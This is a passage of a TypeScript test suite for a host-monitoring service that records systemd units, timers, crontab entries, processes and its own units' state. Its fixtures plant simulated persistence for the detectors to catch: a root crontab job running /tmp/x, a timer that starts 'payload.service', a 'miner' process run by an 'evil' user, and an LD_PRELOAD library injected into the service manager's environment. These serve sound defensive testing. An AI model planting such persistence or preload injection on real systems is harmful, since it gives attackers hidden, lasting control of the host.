  assert.equal(writes(), 4)
  raw.close()
})

test('a FIFO at /etc/crontab cannot stall sample() (run in a child with a timeout)', () => {
  const h = hostSetup(); quiet(h)
  execFileSync('mkfifo', [join(h.paths.etc, 'crontab')])
  const code = `import { hostSensors } from ${JSON.stringify(fileURLToPath(new URL('../src/sensors.ts', import.meta.url)))};
    import { SensorState } from ${JSON.stringify(fileURLToPath(new URL('../src/sensor-state.ts', import.meta.url)))};
    const run = (c, a) => { if (c === 'ss' || a[0] === 'list-units' || a[0] === 'list-unit-files') return ''; throw new Error('x') };
    const s = hostSensors(new SensorState(${JSON.stringify(join(h.dir, 'child.db'))}), run, ${JSON.stringify(h.paths)}, () => {}, () => 1);
    s.sample(); s.sample(); console.log('done')`
  const out = execFileSync(process.execPath, ['--disable-warning=ExperimentalWarning', '--input-type=module', '-e', code], { timeout: 15_000, encoding: 'utf8' })
  assert.match(out, /done/)
})

test('a user unit whose name contains a tab or a space is reported, not mistaken for an own unit', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  symlinkSync('x', join(h.userDir, 'default.target.wants/creature.service\tx'))
  symlinkSync('x', join(h.userDir, 'default.target.wants/own x.service'))
  assert.deepEqual(s.sample().map((e) => (e.payload as { unit: string }).unit), ['creature.service\tx', 'own x.service'])
})

test('an own unit stopped, edited and started again is reported', () => {
  const h = hostSetup(); quiet(h)
  h.out[RUNNING] = 'creature.service loaded active running x\n'
  h.out['systemctl show -p ExecStart --value creature.service'] = '{ path=/a ; argv[]=/a ; }'
  const s = h.sensors(); s.sample()
  h.out[RUNNING] = ''
  assert.deepEqual(s.sample(), [])
  h.out['systemctl show -p ExecStart --value creature.service'] = '{ path=/b ; argv[]=/b ; }'
  assert.deepEqual(s.sample(), [])
  h.out[RUNNING] = 'creature.service loaded active running x\n'
  assert.deepEqual(s.sample().map((e) => e.payload), [{ scope: 'system', unit: 'creature.service', change: 'started', exec: '/b' }])
  assert.deepEqual(h.sensors().sample(), [])
})

test('a user timer records the Unit it starts', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  writeFileSync(join(h.userDir, 'job.timer'), '[Timer]\nOnCalendar=daily\nUnit=payload.service\n')
  symlinkSync(join(h.userDir, 'job.timer'), join(h.userDir, 'default.target.wants/job.timer'))
  assert.deepEqual(s.sample().map((e) => e.payload), [{ scope: 'user', unit: 'job.timer', change: 'enabled', exec: 'payload.service' }])
})

test('the creature uid comes from the env when valid, else the home directory, and never 0 or NaN', () => {
  assert.equal(creatureUidFrom('1001', () => 7), 1001)
  assert.equal(creatureUidFrom(undefined, () => 7), 7)
  assert.equal(creatureUidFrom('', () => 7), 7)
  assert.throws(() => creatureUidFrom('abc', () => 7))
  assert.throws(() => creatureUidFrom('0', () => 7))
  assert.throws(() => creatureUidFrom(undefined, () => 0))
})

// ---- Task 6: the keeper-sensors service ----
import { startSensors, recordStart } from '../src/main-sensors.ts'
import { selfPidFrom } from '../src/proc.ts'
import { EventLog } from '../src/log.ts'
import { readFileSync as readSrc } from 'node:fs'

const serviceSetup = () => {
  const h = hostSetup(); quiet(h)
  writeFileSync(join(h.paths.etc, 'crontab'), '# system\n')
  const root = fakeProc(h.dir, [{ pid: 1, uid: 0, comm: 'systemd', ppid: 0 }])
  const home = join(h.dir, 'fs-home'); mkdirSync(home)
  writeFileSync(join(h.dir, 'dpkg-status'), '')
  const log = new EventLog(join(h.dir, 'events.db'), h.now)
  const svc = startSensors({
    log, state: h.state, run: (c, a) => { const k = `${c} ${a.join(' ')}`; const v = h.out[k]; if (typeof v !== 'string') throw new Error(k); return v },
    paths: { ...h.paths, ...root, dpkg: join(h.dir, 'dpkg-status'), npm: [], pip: [] },
    roots: [{ name: 'home', path: home, skip: [] }], now: h.now, selfPid: 4242,
  })
  return { ...h, root, home, log, svc }
}
const logTypes = (log: EventLog) => log.since(0, 1000).map((e) => e.type)

test('one tick with a fake host appends typed events that verify', () => {
  const s = serviceSetup()
  try {
    s.svc.tick()
    assert.deepEqual(logTypes(s.log), ['host-baseline'])
    const counts = (s.log.since(0, 1)[0].payload as { counts: Record<string, number> }).counts
    assert.equal(counts.cron, 0); assert.equal(counts.classes, 1)
    fakeProc(s.dir, [{ pid: 1, uid: 0, comm: 'systemd', ppid: 0 }, plant])
    writeFileSync(join(s.home, 'new.sh'), 'x')
    writeFileSync(join(s.paths.etc, 'crontab'), '# system\n* * * * * root /tmp/x\n')
    s.clock.t += 300_000; s.svc.tick()
    s.clock.t += 300_000; s.svc.tick()
    const t = logTypes(s.log)
    for (const want of ['host-process', 'host-file', 'host-cron']) assert.ok(t.includes(want), `${want} in ${t}`)
    assert.equal(s.log.verify().ok, true)
    assert.equal(s.state.meta('sensors:lastSampleAt'), String(s.clock.t))
  } finally { s.svc.stop() }
})

test('a failed append loses no event: sensor state is rolled back and the change is re-emitted', () => {
  const s = serviceSetup()
  try {
    s.svc.tick()
    writeFileSync(join(s.paths.etc, 'crontab'), '# system\n* * * * * root /tmp/x\n')
    const real = s.log.appendWithPosition.bind(s.log)
    let fail = true
    s.log.appendWithPosition = (evs, pos) => { if (fail && evs.some((e) => e.source === 'host')) { fail = false; throw new Error('disk full') } return real(evs, pos) }
    s.clock.t += 300_000; s.svc.tick()
    assert.ok(!logTypes(s.log).includes('host-cron'))
    s.clock.t += 300_000; s.svc.tick()
    assert.equal(logTypes(s.log).filter((t) => t === 'host-cron').length, 1)
  } finally { s.svc.stop() }
})

test('a tick over 5 s records a slow-tick error', () => {
  const s = serviceSetup()
  try {
    s.svc.tick()
    // a slow source: the fake clock moves 6 s while systemctl "runs"
    Object.defineProperty(s.out, RUNNING, { get: () => { s.clock.t += 6_000; return '' }, configurable: true })
    s.clock.t += 300_000; s.svc.tick()
    const slow = s.log.since(0, 1000).find((e) => e.type === 'recorder-error' && (e.payload as { name: string }).name === 'slow-tick')
    assert.ok(slow)
    assert.match((slow.payload as { message: string }).message, /^tick took [6-9] s$/)
  } finally { s.svc.stop() }
})

test('a restart after 10 minutes records the gap', () => {
  const s = serviceSetup()
  s.svc.stop()
  recordStart(s.log, s.state, 'sensors', s.now, 'boot-1')
  const first = s.log.since(0, 10).at(-1)!
  assert.deepEqual(first.payload, { service: 'sensors', lastAt: null, downMs: null, bootId: 'boot-1', rebooted: false })
  s.state.setMeta('sensors:lastAt', String(T0 - 600_000))
  recordStart(s.log, s.state, 'sensors', s.now, 'boot-1')
  const e = s.log.since(0, 10).at(-1)!
  assert.equal(e.type, 'recorder-start'); assert.equal(e.source, 'keeper')
  assert.deepEqual(e.payload, { service: 'sensors', lastAt: T0 - 600_000, downMs: 600_000, bootId: 'boot-1', rebooted: false })
  recordStart(s.log, s.state, 'sensors', s.now, 'boot-2')
  assert.equal((s.log.since(0, 10).at(-1)!.payload as { rebooted: boolean }).rebooted, true)
})

test('selfPid comes from /proc/self and fails closed on pid 1', () => {
  const dir = tmp()
  symlinkSync('1234', join(dir, 'self'))
  assert.equal(selfPidFrom(dir), 1234)
  const one = tmp(); symlinkSync('1', join(one, 'self'))
  assert.throws(() => selfPidFrom(one))
  assert.throws(() => selfPidFrom(tmp()))
})

test('a reported non-boot start does not silence that class at later boots', () => {
  const { dir, now, state } = setup()
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }
  const miner = { pid: 301, uid: 101, user: 'evil', comm: 'miner', unit: 'miner.service' }
  const sensor = new ProcessSensor(state, fakeProc(dir, [base]), now, { selfPid: 4242 })
  sensor.sample()
  fakeProc(dir, [base, miner]); sensor.sample()
  assert.deepEqual(types(sensor.sample()), ['host-process'])
  fakeProc(dir, [base, miner], { bootId: 'boot-2' })
  const evs = sensor.sample()
  assert.ok(evs.some((e) => (e.payload as { comm?: string }).comm === 'miner'), 'miner is reported at the boot')
})

test('the recorder no longer samples the host', () => {
  const src = readSrc(fileURLToPath(new URL('../src/main-recorder.ts', import.meta.url)), 'utf8')
  assert.doesNotMatch(src, /HostSensor|hostSensors|pollHost|ProcessSensor/)
})

test('while a sensors tick holds its transaction, the recorder and the event log are written at once', () => {
  const s = serviceSetup()
  try {
    s.svc.tick()
    const recorder = new SensorState(join(s.dir, 'recorder.db'))
    const other = new EventLog(join(s.dir, 'events.db'), s.now)
    let ms = -1
    Object.defineProperty(s.out, RUNNING, { get: () => {
      const t = performance.now()
      recorder.setMeta('recorder:lastAt', '1')
      other.append({ at: 0, wakeId: null, source: 'keeper', type: 'owner-note', payload: {} })
      ms = performance.now() - t
      return ''
    }, configurable: true })
    s.clock.t += 300_000; s.svc.tick()
    assert.ok(ms >= 0 && ms < 500, `took ${ms} ms`)
    assert.equal(s.state.meta('sensors:lastSampleAt'), String(s.clock.t))
  } finally { s.svc.stop() }
})

const ownShow = (pids: number[]) => ['creature.service', 'keeper-helper.service', 'keeper-recorder.service', 'keeper-sensors.service', 'keeper-web.service', 'keeper-board.service', 'keeper-relay.service']
  .map((u, k) => `Id=${u}\nMainPID=${pids[k]}\n`).join('\n')

test("our own units' main pids are recorded, and reported again when one changes", () => {
  const h = hostSetup(); quiet(h)
  h.out[OWN_SHOW] = ownShow([100, 200, 300, 0, 500, 600, 700])
  const s = h.sensors()
  const own = (evs: { type: string; payload: unknown }[]) => evs.filter((e) => e.type === 'host-own-units').map((e) => e.payload)
  h.out[OWN_ENV] = 'LANG=C\n'
  const units = { 'creature.service': 100, 'keeper-helper.service': 200, 'keeper-recorder.service': 300, 'keeper-web.service': 500, 'keeper-board.service': 600, 'keeper-relay.service': 700 }
  const first = own(s.sample()) as { units: Record<string, number>; fingerprints: Record<string, string> }[]
  assert.deepEqual(first.map((p) => p.units), [units])
  assert.equal(Object.keys(first[0].fingerprints).length, 7)
  assert.deepEqual(own(s.sample()), [])
  h.out[OWN_SHOW] = ownShow([100, 200, 300, 0, 501, 600, 700])
  assert.deepEqual(own(s.sample()).map((p) => (p as { units: unknown }).units), [{ ...units, 'keeper-web.service': 501 }])
  h.out[OWN_ENV] = 'LANG=C\nLD_PRELOAD=/tmp/x.so\n' // injected through the manager environment
  const next = own(s.sample()) as { fingerprints: Record<string, string>; manager: string }[]
  assert.equal(next.length, 1)
  assert.notEqual(next[0].manager, (first[0] as unknown as { manager: string }).manager)
  assert.deepEqual(next[0].fingerprints, first[0].fingerprints) // the manager is fingerprinted once, not per unit
})
